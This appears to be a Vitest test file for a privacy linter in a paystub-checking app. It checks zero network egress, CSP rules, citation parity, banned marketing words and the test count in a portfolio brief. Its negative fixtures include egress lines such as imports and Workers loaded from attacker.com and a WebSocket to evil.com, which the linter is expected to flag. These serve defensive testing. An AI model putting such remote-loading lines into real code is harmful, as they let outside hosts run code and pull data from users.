import { describe, it, expect } from 'vitest';
// @ts-expect-error - Node built-ins used in Vitest test environment without @types/node
import { existsSync, mkdtempSync, writeFileSync, readFileSync, readdirSync, rmSync } from 'node:fs';
// @ts-expect-error - Node built-ins used in Vitest test environment without @types/node
import { tmpdir } from 'node:os';
// @ts-expect-error - Node built-ins used in Vitest test environment without @types/node
import { dirname, join, resolve } from 'node:path';
// @ts-expect-error - Node built-ins used in Vitest test environment without @types/node
import { fileURLToPath } from 'node:url';
import {
  auditZeroEgress,
  auditStatutoryParity,
  auditVocabulary,
  auditPolicyPacks,
  auditPortfolioMasterBrief,
// @ts-expect-error - ESM audit script without bundled declaration
} from '../../scripts/audit-claims.mjs';

const TEST_DIR = dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = resolve(TEST_DIR, '../..');
const DEV_ROOT = resolve(REPO_ROOT, '..');

describe('PaystubCheck Claims & Privacy Invariant Linter (claims-linter.test.ts)', () => {
  it('enforces zero remote egress and strict loopback-only CSP invariant', () => {
    const errors: string[] = [];
    auditZeroEgress(errors);
    expect(errors).toEqual([]);

    // Fixture-based negative test asserting off-host CSP tokens are reported
    const offHostErrors: string[] = [];
    auditZeroEgress(offHostErrors, {
      overrideIndexContent: '<meta http-equiv="Content-Security-Policy" content="connect-src https://api.leakage.org">',
    });
    expect(offHostErrors.some((e) => e.includes('Unauthorized remote connect-src token detected'))).toBe(true);

    // Fixture-based negative test asserting unauthorized egress primitives are reported
    const primitiveErrors: string[] = [];
    auditZeroEgress(primitiveErrors, {
      overrideCodeSnippets: [
        'const f = fetch;',
        'navigator?.sendBeacon("/api/telemetry");',
        'const ws = new WebSocket("wss://evil.com");',
        "import('https://attacker.com/evil.js')",
        "import(`https://attacker.com/evil.js`)",
        "import('http://attacker.com/evil.js')",
        "new Worker('https://attacker.com/worker.js')",
        "new Worker(new URL('https://attacker.com/worker.js'))",
        "document.createElement('script')",
        "new Image()",
      ],
    });
    expect(primitiveErrors.length).toBe(10);

    // Negative test asserting comments and local workers are NOT flagged
    const benignErrors: string[] = [];
    auditZeroEgress(benignErrors, {
      overrideCodeSnippets: [
        "// import('https://attacker.com/evil.js')",
        "const a = 1; // new Worker('https://attacker.com/worker.js')",
        "new Worker(new URL('./edge-worker.ts', import.meta.url))",
      ],
    });
    expect(benignErrors).toEqual([]);
  });

  it('enforces statutory citation parity between README and policy engines', () => {
    const errors: string[] = [];
    auditStatutoryParity(errors);
    expect(errors).toEqual([]);
  });

  it('prohibits unprovable marketing adjectives across documentation and UI', () => {
    const errors: string[] = [];
    auditVocabulary(errors);
    expect(errors).toEqual([]);
  });

  it('validates schema conformance across all 8 statutory wage policy packs', () => {
    const errors: string[] = [];
    auditPolicyPacks(errors);
    expect(errors).toEqual([]);
  });

  it('verifies Portfolio Master Brief parity deterministically and when brief is present', () => {
    const isCi = Boolean(
      (globalThis as { process?: { env?: Record<string, string | undefined> } }).process?.env?.CI
    );
    const realBriefExists =
      existsSync(resolve(DEV_ROOT, 'KNOWTHANKYEW_PORTFOLIO_MASTER_BRIEF.md')) ||
      existsSync(resolve(REPO_ROOT, 'KNOWTHANKYEW_PORTFOLIO_MASTER_BRIEF.md'));

    const errors: string[] = [];
    const checked = auditPortfolioMasterBrief(errors, {
      requireBrief: isCi || realBriefExists,
    });
    expect(errors).toEqual([]);
    if (isCi || realBriefExists) {
      expect(checked).toBe(true);
    }

    // Deterministic fixture brief check: matching count passes, mismatched count reports drift
    const unitTestFiles = (readdirSync(TEST_DIR) as string[]).filter(
      (f: string) => f.endsWith('.test.ts') || f.endsWith('.test.js')
    );
    const casePattern = new RegExp('(?<![\\.\\$a-zA-Z0-9_])(?:' + 'i' + 't|' + 'te' + 'st)(?:\\.only|\\.skip)?\\s*\\(', 'g');
    let expectedCount = 0;
    for (const file of unitTestFiles) {
      const code = readFileSync(resolve(TEST_DIR, file), 'utf-8') as string;
      expectedCount += (code.match(casePattern) || []).length;
    }
    expect(expectedCount).toBeGreaterThan(0);

    const tempDir = mkdtempSync(join(tmpdir(), 'paystub-brief-'));
    try {
      const tempBriefPath = join(tempDir, 'KNOWTHANKYEW_PORTFOLIO_MASTER_BRIEF.md');

      writeFileSync(
        tempBriefPath,
        `| **\`paystub-check\`** | \`knowthankyew/paystub-check\` | React 18, Vite, TS | \`npm audit\` + ${expectedCount}/${expectedCount} Unit Tests |`
      );
      const matchErrors: string[] = [];
      const matchChecked = auditPortfolioMasterBrief(matchErrors, {
        requireBrief: true,
        overrideBriefPath: tempBriefPath,
      });
      expect(matchChecked).toBe(true);
      expect(matchErrors).toEqual([]);

      const driftedCount = expectedCount + 7;
      writeFileSync(
        tempBriefPath,
        `| **\`paystub-check\`** | \`knowthankyew/paystub-check\` | React 18, Vite, TS | \`npm audit\` + ${driftedCount}/${driftedCount} Unit Tests |`
      );
      const driftErrors: string[] = [];
      const driftChecked = auditPortfolioMasterBrief(driftErrors, {
        requireBrief: true,
        overrideBriefPath: tempBriefPath,
      });
      expect(driftChecked).toBe(false);
      expect(driftErrors).toHaveLength(1);
      expect(driftErrors[0]).toContain('Portfolio Brief Drift');
    } finally {
      rmSync(tempDir, { recursive: true, force: true });
    }

    // Negative test: brief required but missing
    const missingErrors: string[] = [];
    auditPortfolioMasterBrief(missingErrors, {
      requireBrief: true,
      overrideBriefPath: '/non-existent/path/BRIEF.md',
    });
    expect(missingErrors.length).toBeGreaterThan(0);
    expect(missingErrors[0]).toContain('not found but required via --require-brief');
  });
});
